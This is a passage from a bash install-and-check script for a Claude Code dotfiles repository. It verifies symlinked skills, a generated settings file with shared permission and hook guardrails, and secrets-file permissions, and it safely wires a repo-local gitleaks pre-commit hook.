    bad "$CLAUDE_DIR does not exist — run 'bash scripts/install.sh'"
  fi

  local link target
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    check_link "$CLAUDE_DIR/$link" "$REPO_DIR/$target"
  done < <(projections)

  local entry name
  for entry in "$REPO_DIR/$SKILLS_SRC_REL"/*/; do
    [ -d "$entry" ] || continue
    name="$(basename "$entry")"
    check_link "$CLAUDE_DIR/$SKILLS_LINK_REL/$name" "$REPO_DIR/$SKILLS_SRC_REL/$name"
  done

  # A skill removed from home/skills/ leaves a dangling link behind, since
  # nothing prunes ~/.claude/skills. Advisory: machine-local skills legitimately
  # live here too, so only broken links are reported.
  local dangling
  for dangling in "$CLAUDE_DIR/$SKILLS_LINK_REL"/*; do
    [ -L "$dangling" ] || continue
    [ -e "$dangling" ] && continue
    warn "$dangling is a dangling symlink → $(readlink "$dangling") (its skill is gone from home/skills/; remove the link)"
  done

  check_forge_projection

  # settings.json: real file, parses, and matches what we would generate RIGHT
  # NOW. Content comparison, not mtime+marker: a hand-edit that keeps the
  # _generated key and touches the file passed the old freshness heuristic
  # while carrying arbitrary settings.
  local out="$CLAUDE_DIR/settings.json"
  if [ -L "$out" ]; then
    bad "$out is a symlink — it must be a generated real file"
  elif [ ! -f "$out" ]; then
    bad "$out is missing"
  elif ! jq empty "$out" >/dev/null 2>&1; then
    bad "$out is not valid JSON"
  elif ! jq -e 'has("_generated")' "$out" >/dev/null 2>&1; then
    bad "$out lacks the _generated marker — it was not produced by install.sh"
  else
    ok "$out is generated and parses"
    if [ "$(cat "$out")" = "$(render_settings)" ]; then
      ok "$out matches home/settings.base.json + settings.machine.json"
    else
      bad "$out differs from what install.sh would generate (hand-edited, or its inputs changed) — re-run 'bash scripts/install.sh'"
    fi
    check_rendered_policy "$out"
  fi

  # Source-tree purity: no git-ignored runtime entries left in the repo tree.
  # Only '!!' (ignored) entries count — a plain-untracked '??' file is the
  # user's business, not runtime leakage, and must not fail the check.
  local -a stragglers=()
  local purity_rc=0
  collect_runtime_entries || purity_rc=$?
  if [ "$purity_rc" -ne 0 ]; then
    bad "could not inspect the repo tree for runtime entries — git status failed (exit $purity_rc): $RUNTIME_PROBE_ERR"
  else
    local rec path entry_status
    for rec in ${RUNTIME_ENTRIES[@]+"${RUNTIME_ENTRIES[@]}"}; do
      entry_status="${rec:0:2}"
      path="${rec:3}"
      path="${path%/}"
      [ -n "$path" ] || continue
      case "$path" in
        .DS_Store|*/.DS_Store) continue ;;
      esac
      [ "$entry_status" = '!!' ] && stragglers+=("$path")
    done
    if [ ${#stragglers[@]} -eq 0 ]; then
      ok "no runtime (git-ignored) entries inside the repo tree"
    else
      bad "runtime entries still inside the repo tree: ${stragglers[*]}"
    fi
  fi

  # secrets.env must not be world/group readable.
  local secrets="$CLAUDE_DIR/secrets.env"
  if [ -f "$secrets" ]; then
    local mode
    mode="$(perms "$secrets")"
    if [ "$mode" = "600" ]; then
      ok "$secrets is mode 0600"
    else
      bad "$secrets is mode $mode, expected 600"
    fi
  fi

  check_git_hooks

  say ""
  if [ "$fail" -ne 0 ]; then
    say "check FAILED (${#failures[@]} problem(s)):"
    printf '  - %s\n' "${failures[@]}"
    return 1
  fi
  say "check passed."
  return 0
}

# Defense in depth: even if the merge or the overlay allowlist were subverted,
# the file Claude Code actually loads must still carry the shared guardrails.
# Asserted against home/settings.base.json rather than a hardcoded list so it
# tracks the base automatically.
check_rendered_policy() {
  local out="$1" base="$REPO_DIR/$SETTINGS_BASE_REL"
  local missing

  missing="$(jq -r --slurpfile b "$base" \
    '($b[0].permissions.ask // []) - (.permissions.ask // []) | .[]' "$out" 2>/dev/null || true)"
  if [ -n "$missing" ]; then
    bad "$out is missing permissions.ask entries from the shared base: $(tr '\n' ' ' <<<"$missing")"
  else
    ok "$out carries every permissions.ask entry from the shared base"
  fi

  missing="$(jq -r --slurpfile b "$base" \
    '($b[0].permissions.deny // []) - (.permissions.deny // []) | .[]' "$out" 2>/dev/null || true)"
  if [ -n "$missing" ]; then
    bad "$out is missing permissions.deny entries from the shared base: $(tr '\n' ' ' <<<"$missing")"
  else
    ok "$out carries every permissions.deny entry from the shared base"
  fi

  # AB#535: render_settings absolutizes "$HOME/..."-spelled hook commands at
  # render time; the base source keeps the literal $HOME spelling on purpose
  # (see render_settings). Rewrite the base's commands the same way before
  # comparing, so this stays a "same hooks" check rather than a
  # "same spelling" check that would fail on every correctly-rendered file.
  # shellcheck disable=SC2016  # literal $HOME/ prefix inside a jq string, not a shell expansion
  if jq -e --slurpfile b "$base" --arg home "$HOME" \
    '.hooks.PreToolUse == ($b[0].hooks.PreToolUse
       | map(.hooks |= map(.command |=
           (if startswith("$HOME/") then $home + "/" + ltrimstr("$HOME/") else . end))))' \
    "$out" >/dev/null 2>&1; then
    ok "$out carries the shared hooks.PreToolUse block"
  else
    bad "$out does not carry the shared hooks.PreToolUse block from home/settings.base.json"
  fi
}

# AB#639 / REQ-635: the projected forge port must be present, current, and must
# contain NOTHING ELSE.
#
# "Nothing else" is not tidiness. port.sh enumerates its available platforms by
# globbing this very directory, so any extra .sh file dropped in here becomes a
# selectable FORGE_PLATFORM that the dispatcher will source — a stray file is an
# adapter. queue.sh is the named case (see the projection map's comment) and is
# reported specifically, because its presence here is the exact substitute path
# REQ-635 forbids rather than a generic stray.
check_forge_projection() {
  local dir="$CLAUDE_DIR/$FORGE_LINK_REL"
  local name found=0 before

  forge_refuse_source_symlinks

  # Judged FIRST. A symlinked ~/.claude/forge would let every assertion below
  # resolve through the link and report a clean projection for a directory
  # port.sh is not even looking at (it resolves its own location with `cd -P`).
  forge_dir_usable "$dir" || return 0

  while IFS= read -r name; do
    [ -n "$name" ] || continue
    found=1
    check_link "$dir/$name" "$REPO_DIR/$FORGE_SRC_REL/$name"
  done < <(forge_port_files)
  if [ "$found" -eq 0 ]; then
    bad "no forge port files found under $REPO_DIR/$FORGE_SRC_REL — an onboarded project would have no code-host port to publish through"
    return 0
  fi

  # check_link has already reported every missing link; with no directory at
  # all there is nothing to scan for strays, and claiming it is clean would be
  # a green line on an uninstalled runtime.
  [ -d "$dir" ] || return 0

  # Counted, not a `fail` flag compare: `fail` is already 1 whenever anything
  # earlier in the run failed, so comparing it would print the clean line over
  # the top of this scan's own findings.
  before="${#failures[@]}"
  forge_report_strays "$dir"
  [ "${#failures[@]}" -eq "$before" ] && ok "$dir carries only the projected forge port (no $FORGE_NOT_PROJECTED, no stray adapter)"
  return 0
}

check_link() {
  local link="$1" want="$2"
  if [ ! -L "$link" ]; then
    bad "$link is not a symlink"
    return
  fi
  local got
  got="$(readlink "$link")"
  if [ "$got" != "$want" ]; then
    bad "$link → $got (expected $want)"
    return
  fi
  if [ ! -e "$link" ]; then
    bad "$link → $want, which does not exist"
    return
  fi
  ok "$link → $want"
}

# stat(1) is not portable between BSD (macOS) and GNU (CI) — normalise here.
# `stat -f` means "custom FORMAT" on BSD but "filesystem status" on GNU, where
# it takes no FORMAT argument at all: GNU stat then treats the format string
# as an extra FILE operand, fails to stat it, but still prints filesystem
# info for the real file to STDOUT before exiting non-zero. `2>/dev/null`
# only silences stderr, so that stray stdout used to survive into the `||`
# fallback's output and corrupt it (e.g. a real "600" mode became a
# multi-line blob with "600" appended at the end, never comparing equal to
# "600"). Only trust an attempt's stdout when that same attempt succeeded.
mtime() {
  [ -e "$1" ] || { echo 0; return; }
  local out
  out="$(stat -c %Y "$1" 2>/dev/null)" && { printf '%s\n' "$out"; return; }
  stat -f %m "$1"
}
perms() {
  local out
  out="$(stat -c '%a' "$1" 2>/dev/null)" && { printf '%s\n' "$out"; return; }
  stat -f '%Lp' "$1"
}

# ── Step F: git hooks (secret-scan pre-commit, AB#523) ───────────────────────
# `core.hooksPath` is set LOCAL to this repo's own .git/config, never
# globally (`git config --global`): a global hooksPath would silently point
# EVERY repo on the machine at this repo's gitleaks rule and .gitleaks.toml,
# which is specific to dotfiles-claude's own secrets (AzDO/Figma PATs). Local
# scope also means this survives the source/runtime split cleanly: the hook
# script lives in the repo's own working tree (scripts/git-hooks/pre-commit,
# tracked by git, same as any other script here) and is wired through the
# repo's own git config — neither depends on $CLAUDE_DIR at all, so it works
# whether or not ~/.claude has been migrated off the legacy whole-repo symlink
# yet. That is the property AB#523 asked for: "the only control that helps a
# still-symlinked machine."
GIT_HOOKS_DIR="scripts/git-hooks"

# git resolves a RELATIVE core.hooksPath against the repository's top-level
# working directory ($REPO_DIR) — never the caller's cwd. Getting this wrong
# is a real clobber, not a theoretical one: security review reproduced it by
# invoking install.sh from /tmp against a repo with core.hooksPath=.husky —
# resolving ".husky" against /tmp (cwd) instead of $REPO_DIR made
# hookspath_has_real_hook look at a directory that doesn't exist there, judge
# "no real hook", and silently repoint (and thereby stop) a real Husky
# install. An absolute path, or a `~`-prefixed one, is used as given (matching
# git's own resolution rules); anything else is joined onto $REPO_DIR.
# This is NOT a full model of git's rules (`~user/` and `%(prefix)/` read as
# repo-relative here), so it decides nothing about which hook git runs —
# git_runs_our_pre_commit asks git for that, and install_git_hooks hands the
# helpers below git's own absolute hooks dir.
# Quoted "~/"* below, deliberately: an UNQUOTED ~/* case pattern is
# tilde-expanded by bash itself at parse time (into the current user's own
# home dir, e.g. /Users/alice/*), never the literal two-character string
# "~/" — so it silently never matched and was unreachable dead code behind
# the /* arm above. Quoting suppresses expansion, which is exactly what a
# case PATTERN meant to match a literal leading tilde needs; the trailing
# glob (*) stays unquoted so it still matches as a wildcard. shellcheck's
# SC2088 ("tilde does not expand in quotes") is the general-purpose warning
# for this shape and is a false positive here — non-expansion is the point.
# shellcheck disable=SC2088
resolve_hookspath() {
  local dir="$1"
  case "$dir" in
    '') return 1 ;;
    /*) printf '%s\n' "$dir" ;;
    "~")   printf '%s\n' "$HOME" ;;
    "~/"*) printf '%s\n' "$HOME/${dir#\~/}" ;;
    *)     printf '%s\n' "$REPO_DIR/$dir" ;;
  esac
}

# AB#706: does a commit in $REPO_DIR actually run OUR pre-commit? A string
# compare of core.hooksPath against "scripts/git-hooks" is wrong both ways.
# Too strict: Claude Code's worktree creation rewrites the shared .git/config's
# value to the ABSOLUTE path of that same directory, which --check FAILed and
# apply sent to "resolve by hand". Too lax, for any re-implementation of git's
# path rules in this script: git expands `~user/` and `%(prefix)/`, keeps a
# trailing newline that `$(git config --get)` strips, and reads include.path,
# includeIf and config.worktree overrides that `git config --local --get` never
# sees — each of which once let --check say "ok" while git ran something else.
# So git itself is the oracle: `rev-parse --git-path hooks/pre-commit` goes
# through the same path machinery git uses to find the hook it runs, with the
# effective core.hooksPath already applied, and `--path-format=absolute`
# (git >= 2.31) makes the answer absolute and symlink-resolved; `-ef` then
# compares it to our file by device+inode.
# It is asked FROM THE WORK TREE, the way `git commit` asks: commit chdirs to
# the work tree before resolving a relative hooksPath, but a bare
# `git -C "$REPO_DIR" rev-parse` resolves it against $REPO_DIR — and the two
# differ when core.worktree points elsewhere (the canonical relative value
# then names <worktree>/scripts/git-hooks, which is what commit runs). So the
# toplevel and git dir are discovered first and passed explicitly.
# Sets GIT_PRE_COMMIT to git's answer (empty if git could not give one) and
# returns 0 = git runs $REPO_DIR/$GIT_HOOKS_DIR/pre-commit; 1 = it runs
# something else, or nothing; 2 = git could not answer; 3 = our pre-commit is
# missing, so nothing can be "ours". Everything but 0 is fail-closed "not ours".
# An older git does not fail on --path-format: rev-parse echoes unknown flags
# back and exits 0, so anything that is not a single absolute path is rc 2.
GIT_PRE_COMMIT=""
git_runs_our_pre_commit() {
  local ours="$REPO_DIR/$GIT_HOOKS_DIR/pre-commit" top gitdir
  GIT_PRE_COMMIT=""
  top="$(git -C "$REPO_DIR" rev-parse --show-toplevel 2>/dev/null)" || return 2
  gitdir="$(git -C "$REPO_DIR" rev-parse --absolute-git-dir 2>/dev/null)" || return 2
  [ -n "$top" ] && [ -n "$gitdir" ] || return 2
  GIT_PRE_COMMIT="$(git --git-dir="$gitdir" --work-tree="$top" -C "$top" rev-parse --path-format=absolute --git-path hooks/pre-commit 2>/dev/null)" || { GIT_PRE_COMMIT=""; return 2; }
  case "$GIT_PRE_COMMIT" in
    /*) ;;
    *) GIT_PRE_COMMIT=""; return 2 ;;
  esac
  [ -e "$ours" ] || return 3
  [ "$GIT_PRE_COMMIT" -ef "$ours" ]
}

# Reads core.hooksPath into the variable named $1, byte-exact: `$(git config
# --get)` would strip a trailing newline git keeps as part of the value, and
# then a value of "scripts/git-hooks<newline>" (under which no hook runs) would
# read as canonical. The trailing `x` sentinel survives the substitution; only
# git's own record terminator is removed. Remaining args are git-config scope
# flags (`--local`); none = the effective value, includes and config.worktree
# included. Unset reads as empty.
read_hookspath() {
  local __var="$1" __v
  shift
  __v="$(git -C "$REPO_DIR" config "$@" --get core.hooksPath 2>/dev/null && printf x)" || true
  __v="${__v%x}"
  __v="${__v%$'\n'}"
  printf -v "$__var" '%s' "$__v"
}

# A core.hooksPath value quoted for a one-line message: '…' normally, bash's
# $'…' form when it carries a newline or other control character.
show_hookspath() {
  case "$1" in
    *[![:print:]]*) printf '%q' "$1" ;;
    *) printf "'%s'" "$1" ;;
  esac
}

# Where the effective core.hooksPath comes from (git's --show-origin, e.g.
# "file:.git/config.worktree"), for messages.
hookspath_origin() {
  local o
  o="$(git -C "$REPO_DIR" config --show-origin --get core.hooksPath 2>/dev/null | head -n 1 | cut -f1)" || true
  printf '%s' "${o:-an unknown origin}"
}

# " (from <origin>…)" when the effective value ($2) is not the one in
# .git/config's own [core] section ($1) — an include, includeIf,
# config.worktree, or global/system scope supplies it — else nothing.
hookspath_override_note() {
  [ "$1" != "$2" ] || return 0
  if [ -n "$1" ]; then
    printf ' (from %s, overriding .git/config'"'"'s %s)' "$(hookspath_origin)" "$(show_hookspath "$1")"
  else
    printf ' (from %s)' "$(hookspath_origin)"
  fi
}

# The fail-closed messages for git_runs_our_pre_commit's rc 2 and 3, shared by
# apply and --check.
hookspath_unverifiable() {
  case "$1" in
    2) bad "core.hooksPath: could not ask git which pre-commit runs (no resolvable work tree/git dir for $REPO_DIR, or a git older than 2.31 without 'rev-parse --path-format'; this is $(git --version 2>/dev/null || echo 'no git')) — treating the wiring as NOT ours" ;;
    *) bad "core.hooksPath: cannot confirm git runs $GIT_HOOKS_DIR/pre-commit — that file is missing from $REPO_DIR" ;;
  esac
}

# Writes the canonical spelling to .git/config, then asks git again: a
# higher-precedence source (config.worktree, a later include) can still win
# over .git/config's [core] value, or core.worktree can root the relative
# value somewhere else, and then the write changed nothing git does.
set_hookspath_canonical() {
  local rc=0
  act "git config --local core.hooksPath $GIT_HOOKS_DIR"
  do_apply || return 0
  git -C "$REPO_DIR" config --local core.hooksPath "$GIT_HOOKS_DIR"
  git_runs_our_pre_commit || rc=$?
  [ "$rc" -eq 0 ] || bad "set core.hooksPath=$GIT_HOOKS_DIR in .git/config, but git still runs $(show_hookspath "$GIT_PRE_COMMIT"), not $GIT_HOOKS_DIR/pre-commit (effective core.hooksPath from $(hookspath_origin)); resolve by hand, then re-run"
}

# A pre-existing core.hooksPath (or git's own default hooks dir, when unset —
# see install_git_hooks) is only a real conflict if the directory it names
# contains an actual hook (a file NOT ending .sample — those are git's own
# inert templates, installed by every `git init`/worktree add and present
# whether or not anyone ever customised them). Treating "hooksPath is set" by
# itself as a conflict would hard-fail install.sh on the common case where it
# is explicitly pinned to git's own stock hooks dir (observed in the wild: git
# itself, or another tool, can set core.hooksPath=<repo>/.git/hooks verbatim,
# which is functionally identical to unset). Only a directory holding a real
# hook script is something a human deliberately set up and install.sh must not
# silently override.
# The `x` sentinel (here and in list_real_hooks) keeps a trailing newline in
# the dir: git's hooks dir for core.hooksPath="scripts/git-hooks<newline>" is
# "…/git-hooks<newline>", which holds nothing — a plain `$(…)` would strip it
# and look in our own scripts/git-hooks instead.
hookspath_has_real_hook() {
  local dir f
  dir="$(resolve_hookspath "$1" && printf x)" || return 1
  dir="${dir%x}"; dir="${dir%$'\n'}"
  [ -d "$dir" ] || return 1
  for f in "$dir"/*; do
    [ -e "$f" ] || continue
    case "$f" in
      *.sample) continue ;;
    esac
    return 0
  done
  return 1
}

# Names the real (non-.sample) hooks in a hookspath dir, one per line — used
# to tell a human WHAT would be shadowed, not just that something would be.
list_real_hooks() {
  local dir f
  dir="$(resolve_hookspath "$1" && printf x)" || return 0
  dir="${dir%x}"; dir="${dir%$'\n'}"
  [ -d "$dir" ] || return 0
  for f in "$dir"/*; do
    [ -e "$f" ] || continue
    case "$f" in
      *.sample) continue ;;
    esac
    printf '%s\n' "$f"
  done
}

install_git_hooks() {
  say "== Git hooks (secret-scan pre-commit) =="
  # got = .git/config's own [core] value (the one install.sh writes); eff = the
  # value git actually uses. git_runs_our_pre_commit, not either string, decides.
  local want="$GIT_HOOKS_DIR" got eff note hooks_dir rc=0
  read_hookspath got --local
  read_hookspath eff
  note="$(hookspath_override_note "$got" "$eff")"
  git_runs_our_pre_commit || rc=$?
  if [ "$rc" -ge 2 ]; then
    hookspath_unverifiable "$rc"
  elif [ "$rc" -eq 0 ] && [ "$eff" = "$want" ]; then
    ok "core.hooksPath already set to $want$note"
  elif [ "$rc" -eq 0 ] && [ -n "$got" ] && [ -n "$note" ]; then
    # git runs our hook, but through a spelling set ABOVE .git/config's [core]
    # value (config.worktree, a later include) — writing .git/config cannot
    # normalise it, so say where it lives instead of a no-op write.
    warn "core.hooksPath is $(show_hookspath "$eff")$note — the same directory as $want, but install.sh only writes .git/config; normalise it to '$want' at that origin by hand"
  elif [ "$rc" -eq 0 ]; then
    # Same directory, different spelling (AB#706) — not a conflict. Normalise
    # to the canonical relative spelling, which survives the checkout moving
    # and resolves per-worktree.
    say "  (core.hooksPath was $(show_hookspath "$eff")$note — the same directory as $want, spelled differently)"
    set_hookspath_canonical
  elif [ -n "$got" ] && [ -n "$note" ]; then
    # .git/config's own value is overridden from above (see hookspath_override_note);
    # rewriting it would change nothing git does.
    bad "core.hooksPath is $(show_hookspath "$eff")$note — git runs $(show_hookspath "$GIT_PRE_COMMIT"), not $want/pre-commit; install.sh only writes .git/config, so resolve by hand, then re-run"
  else
    # Not ours. Whatever git runs NOW lives in its effective hooks dir — the
    # configured core.hooksPath, or (UNSET) git's own <repo>/.git/hooks, which
    # is not "nothing to lose": commit signing, git-lfs's own hook, or another
    # scanner may live there. Repointing over a real hook would silently stop
    # it running, so that is "resolve by hand", set or unset alike. git's own
    # absolute answer is used (not a re-resolution of the value), so `~user/`,
    # `%(prefix)/`, includes and config.worktree all land where git looks.
    hooks_dir="${GIT_PRE_COMMIT%/pre-commit}"
    if hookspath_has_real_hook "$hooks_dir"; then
      if [ -n "$eff" ]; then
        bad "core.hooksPath is already $(show_hookspath "$eff")$note and holds a real hook — this repo has a custom git-hooks setup; resolve by hand, then re-run"
      else
        bad "core.hooksPath is unset, but $hooks_dir already holds a real hook — repointing it to $want would silently stop that hook running; move it under $want/ (or resolve by hand), then re-run"
      fi
      say "  shadowed: $(list_real_hooks "$hooks_dir" | tr '\n' ' ')"
    else
      [ -z "$eff" ] || say "  (core.hooksPath was $(show_hookspath "$eff")$note, which holds no real hook — safe to repoint)"
      set_hookspath_canonical
    fi
  fi

  if [ -x "$REPO_DIR/$want/pre-commit" ]; then
    ok "$want/pre-commit is executable"
  else
    bad "$want/pre-commit is missing or not executable"
  fi

  if command -v gitleaks >/dev/null 2>&1; then
    ok "gitleaks is available — the pre-commit scan is active"
  else
    warn "gitleaks is not on PATH — the pre-commit hook will WARN and let commits through unscanned until it is installed (e.g. 'brew install gitleaks')"
  fi
  say ""
}

check_git_hooks() {
  # Same oracle as install_git_hooks: "ok" means git runs OUR pre-commit, not
  # that some string matched.
  local want="$GIT_HOOKS_DIR" got eff note fix rc=0
  read_hookspath got --local
  read_hookspath eff
  note="$(hookspath_override_note "$got" "$eff")"
  git_runs_our_pre_commit || rc=$?
  if [ "$rc" -ge 2 ]; then
    hookspath_unverifiable "$rc"
  elif [ "$rc" -eq 0 ] && [ "$eff" = "$want" ]; then
    ok "core.hooksPath is $want$note"
  elif [ "$rc" -eq 0 ]; then
    # Works today, so not a failure (Claude Code's absolute rewrite lands here
    # and must keep --check green) — but only the relative spelling is pinned
    # to this checkout: an absolute or symlinked spelling resolves through
    # whatever that path names at commit time, and a symlink on it can be
    # repointed later without touching git config at all.
    fix="run 'bash scripts/install.sh' to normalise it"
    [ -z "$got" ] || [ -z "$note" ] || fix="install.sh only writes .git/config, so normalise it at that origin by hand"
    warn "core.hooksPath is $(show_hookspath "$eff")$note — the same directory as $want, so git runs its pre-commit today, but a spelling other than '$want' can be repointed later (e.g. through a symlink); $fix"
  else
    fix="run 'bash scripts/install.sh'"
    [ -z "$got" ] || [ -z "$note" ] || fix="install.sh only writes .git/config, so resolve by hand"
    bad "core.hooksPath is $(show_hookspath "$eff")$note (expected $want) — git runs $(show_hookspath "$GIT_PRE_COMMIT"), not $want/pre-commit; $fix"
  fi
  if [ -x "$REPO_DIR/$want/pre-commit" ]; then
    ok "$want/pre-commit is executable"
  else
    bad "$want/pre-commit is missing or not executable"
  fi
  if command -v gitleaks >/dev/null 2>&1; then
    ok "gitleaks is available — the pre-commit scan is active"
  else
    warn "gitleaks is not on PATH — pre-commit secret scanning is inert on this machine until it is installed"
  fi
}

# ── Deprecation notice ────────────────────────────────────────────────────────
# We never edit the user's shell rc — just tell them what to remove.
deprecation_notice() {
  local rc="$HOME/.zshrc"
  [ -f "$rc" ] || return 0
  grep -qE 'shell-sync\.sh|^[[:space:]]*claude\(\)' "$rc" || return 0
  say "== Deprecation =="
  warn "$rc still wires up the retired auto-sync wrapper."
  say "  Remove the 'source .../shell-sync.sh' line (and any claude() wrapper) by hand."
  say "  Sync is now plain 'git pull' in $REPO_DIR, plus 'bash scripts/install.sh'"
  say "  whenever the projection map changes."
  say ""
}

# ── Main ──────────────────────────────────────────────────────────────────────
main() {
  if [ "$MODE" = print-projection ]; then
    print_projection
    return 0
  fi

  say "dotfiles-claude install ($MODE)"
  say "  repo:    $REPO_DIR"
  say "  runtime: $CLAUDE_DIR"
  say ""

  if [ "$MODE" = check ]; then
    check_projection
    return $?
  fi

  migrate_from_symlink || return 1
  project_tree
  generate_settings
  seed_secrets
  register_mcp
  install_git_hooks
  deprecation_notice

  if [ "$fail" -ne 0 ]; then
    say "install FAILED (${#failures[@]} problem(s)):"
    printf '  - %s\n' "${failures[@]}"
    return 1
  fi

  if [ "$MODE" = dry-run ]; then
    say "dry run — nothing was changed."
  else
    say "Done. Verify with: bash scripts/install.sh --check"
  fi
}

# Run main only when executed, not when sourced, so tests can source this file
# and call individual functions (e.g. read_env_value) without running an install.
#
# CAVEAT: source it with NO ARGUMENTS. The argument parser above runs at source
# time regardless of this guard, so `source install.sh --check` still sets MODE,
# and an unrecognised argument still calls `exit 2` — which, when sourced, exits
# the CALLING shell. Sourcing is a test affordance, not a general API.
if [ "${BASH_SOURCE[0]}" = "${0}" ]; then
  main
  exit $?
fi
